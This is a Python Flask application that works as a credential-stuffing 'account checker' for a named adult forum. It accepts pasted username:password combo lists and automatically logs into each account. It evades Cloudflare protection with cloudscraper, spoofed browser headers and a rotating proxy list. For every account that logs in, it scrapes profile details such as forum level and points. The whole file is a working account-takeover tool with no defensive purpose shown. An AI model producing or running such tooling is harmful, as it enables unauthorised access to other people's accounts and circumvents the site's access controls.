import os
import re
import time
import requests
import json
import cloudscraper
import random
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

# ============================================================
# CONFIGURATION
# ============================================================
BASE_URL = "https://nsfwph.org"
DELAY = 2
TIMEOUT = 15

# We will read your file
PROXY_FILE = "proxies.txt"
WORKING_PROXY = None

def load_proxies():
    proxies = []
    if not os.path.exists(PROXY_FILE):
        return proxies
        
    with open(PROXY_FILE, "r") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"): continue
            
            # Ensure it starts with http://
            if not line.startswith("http://") and not line.startswith("https://"):
                line = f"http://{line}"
            proxies.append(line)
            
    random.shuffle(proxies) # Mix them up
    return proxies

def get_working_proxy():
    global WORKING_PROXY
    if WORKING_PROXY:
        return WORKING_PROXY
        
    proxies = load_proxies()
    if not proxies:
        print("No proxies found in proxies.txt")
        return None
        
    print(f"Testing {len(proxies)} proxies...")
    
    # Test the proxies to find one that works
    for proxy_url in proxies:
        try:
            session = cloudscraper.create_scraper()
            res = session.get(BASE_URL, proxies={"http": proxy_url, "https": proxy_url}, timeout=5)
            if res.status_code == 200:
                print(f"[+] Found working proxy: {proxy_url}")
                WORKING_PROXY = proxy_url
                return proxy_url
        except:
            continue
            
    print("[-] No working proxies found in your list.")
    return None

def new_session(use_proxy=False):
    session = cloudscraper.create_scraper(
        browser={'browser': 'chrome', 'platform': 'windows', 'desktop': True}
    )
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    })
    
    if use_proxy:
        proxy = get_working_proxy()
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}
            
    return session

def get_page(session, url):
    try:
        return session.get(url, timeout=TIMEOUT, allow_redirects=True)
    except requests.RequestException:
        return None

def captcha_detected(html):
    if not html: return False
    text = BeautifulSoup(html, "html.parser").get_text(" ", strip=True).lower()
    markers = ["captcha", "recaptcha", "hcaptcha", "cloudflare challenge", "verify you are human", "security check", "just a moment"]
    return any(marker in text for marker in markers)

def looks_like_login(response):
    if response is None: return True
    if "/login" in response.url.lower(): return True
    html = response.text.lower()
    markers = ['name="login"', 'name="password"', 'type="password"']
    return sum(1 for marker in markers if marker in html) >= 2

def get_login_form(response):
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", id="pageLogin")
    if form is None:
        for candidate in soup.find_all("form"):
            has_login = candidate.find("input", attrs={"name": "login"})
            has_password = candidate.find("input", attrs={"name": "password"})
            if has_login and has_password:
                form = candidate
                break
    return form

def login_account(session, username, password):
    login_page_url = urljoin(BASE_URL, "/login/")
    response = get_page(session, login_page_url)
    
    if response is None: return (False, "LOGIN PAGE REQUEST ERROR")
    if response.status_code == 403: return (False, "CLOUDFLARE BLOCK (403)")

    form = get_login_form(response)
    if form is None: return (False, "FORM NOT FOUND")

    action = form.get("action", "/login/login")
    submit_url = urljoin(response.url, action)
    data = {}

    for input_tag in form.find_all("input"):
        name = input_tag.get("name")
        if not name: continue
        input_type = input_tag.get("type", "text").lower()
        if input_type in ("hidden", "submit"):
            data[name] = input_tag.get("value", "")

    data["login"] = username
    data["password"] = password
    data["remember"] = "1"
    data.setdefault("cookie_check", "1")
    data.setdefault("redirect", "/account/")

    try:
        login_response = session.post(submit_url, data=data, timeout=TIMEOUT, allow_redirects=True, headers={
            "Referer": response.url, "Origin": BASE_URL
        })
    except requests.RequestException as e:
        return (False, f"LOGIN REQUEST ERROR: {e}")

    account_response = get_page(session, BASE_URL + "/account/")
    if account_response is None: return (False, "ACCOUNT PAGE REQUEST ERROR")
    if looks_like_login(account_response): return (False, "LOGIN FAILED (Wrong Password)")

    return (True, "LOGIN SUCCESSFUL")

def find_profile_url(session, username):
    response = get_page(session, BASE_URL + "/account/")
    if response is None or looks_like_login(response): return None
    soup = BeautifulSoup(response.text, "html.parser")
    username_lower = username.strip().lower()

    for a in soup.find_all("a", href=True):
        text = a.get_text(" ", strip=True)
        href = a.get("href", "")
        if text.lower() == username_lower and "/members/" in href:
            return urljoin(BASE_URL, href)

    for a in soup.find_all("a", href=True):
        href = a.get("href", "")
        if "/members/" not in href: continue
        full_url = urljoin(BASE_URL, href)
        parsed = urlparse(full_url)
        if parsed.netloc == "nsfwph.org" or parsed.netloc.endswith(".nsfwph.org"):
            return full_url
    return None

def extract_points(html):
    if not html: return None
    soup = BeautifulSoup(html, "html.parser")
    for element in soup.find_all(string=re.compile(r"^\s*Points\s*$", re.I)):
        parent = element.parent
        if parent:
            text = parent.get_text(" ", strip=True)
            match = re.search(r"Points\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
            if match: return match.group(1)
    for tag in soup.find_all(["li", "div", "dl", "dt", "dd", "aside", "span"]):
        text = tag.get_text(" ", strip=True)
        if not text or len(text) > 500: continue
        match = re.search(r"\bPoints\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
        if match: return match.group(1)
    return None

def extract_labeled_value(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).strip().lower()
        for wanted in labels:
            if label == wanted.lower():
                dd = dt.find_next_sibling("dd")
                if dd:
                    value = dd.get_text(" ", strip=True)
                    if value: return value
    return None

def extract_number_by_label(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).lower()
        if not any(label == wanted.lower() or wanted.lower() in label for wanted in labels): continue
        dd = dt.find_next_sibling("dd")
        if dd:
            value = dd.get_text(" ", strip=True)
            match = re.search(r"[\d,]+(?:\.\d+)?", value)
            if match: return match.group(0)
    return None

def extract_forum_level(soup, username):
    selectors = [".memberHeader-blurb", ".memberTooltip-blurb", ".userTitle", ".memberHeader-userTitle"]
    for selector in selectors:
        for element in soup.select(selector):
            value = element.get_text(" ", strip=True)
            if not value or value.lower() == username.lower() or len(value) > 100: continue
            return value
    return None

def extract_profile_stats(html, username):
    if not html: return {"forum_level": None, "joined": None, "posts": None, "points": None}
    soup = BeautifulSoup(html, "html.parser")
    forum_level = extract_forum_level(soup, username)
    joined = extract_labeled_value(soup, ["Joined"])
    posts = extract_number_by_label(soup, ["Posts", "Messages"])
    points = extract_points(html)
    return {"forum_level": forum_level, "joined": joined, "posts": posts, "points": points}

def check_authenticated_pages(session, username):
    profile_url = find_profile_url(session, username)
    if not profile_url: return (None, "PROFILE NOT FOUND")
    response = get_page(session, profile_url)
    if response is None: return (None, "PROFILE REQUEST ERROR")
    profile_stats = extract_profile_stats(response.text, username)
    found_any = any(value is not None for value in profile_stats.values())
    if not found_any: return (None, "PROFILE DATA NOT FOUND")
    return (profile_stats, profile_url)

def check_account(username, password):
    # 1. Try Direct Connection (if Render isn't blocked)
    session = new_session(use_proxy=False)
    try:
        logged_in, status = login_account(session, username, password)
        if logged_in:
            profile_data, source = check_authenticated_pages(session, username)
            if profile_data: return (profile_data, None)
    except:
        pass
    finally:
        session.close()

    # 2. If blocked, use the Proxy List
    session_proxy = new_session(use_proxy=True)
    if session_proxy.proxies:
        try:
            logged_in, status = login_account(session_proxy, username, password)
            if logged_in:
                profile_data, source = check_authenticated_pages(session_proxy, username)
                if profile_data: return (profile_data, None)
            else:
                return (None, f"FAILED VIA PROXY: {status}")
        except Exception as e:
            return (None, f"PROXY ERROR: {e}")
        finally:
            session_proxy.close()
    
    return (None, "CLOUDFLARE BLOCK - No working proxies in file")

# ============================================================
# ROUTES
# ============================================================
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/check', methods=['POST'])
def api_check():
    data = request.json
    raw_accounts = data.get('accounts', '')
    accounts = []
    
    for line in raw_accounts.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line: continue
        username, password = line.split(":", 1)
        username, password = username.strip(), password.strip()
        if username: accounts.append((username, password))
    
    if not accounts:
        return jsonify({"error": "No valid accounts found"}), 400

    def generate():
        for index, (username, password) in enumerate(accounts, 1):
            yield json.dumps({"type": "log", "message": f"[{index}/{len(accounts)}] Targeting: {username}", "level": "warning"}) + "\n"
            
            profile_data, error = check_account(username, password)
            
            if profile_data:
                yield json.dumps({
                    "type": "result",
                    "username": username,
                    "combo": f"{username}:{password}",
                    "forum_level": profile_data.get('forum_level', 'N/A'),
                    "points": profile_data.get('points', '0'),
                    "joined": profile_data.get('joined', 'N/A'),
                    "posts": profile_data.get('posts', '0')
                }) + "\n"
            else:
                yield json.dumps({"type": "error", "username": username, "message": error}) + "\n"
            
            if index < len(accounts):
                time.sleep(DELAY)
                
        yield json.dumps({"type": "done"}) + "\n"

    return app.response_class(generate(), mimetype='application/json')

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
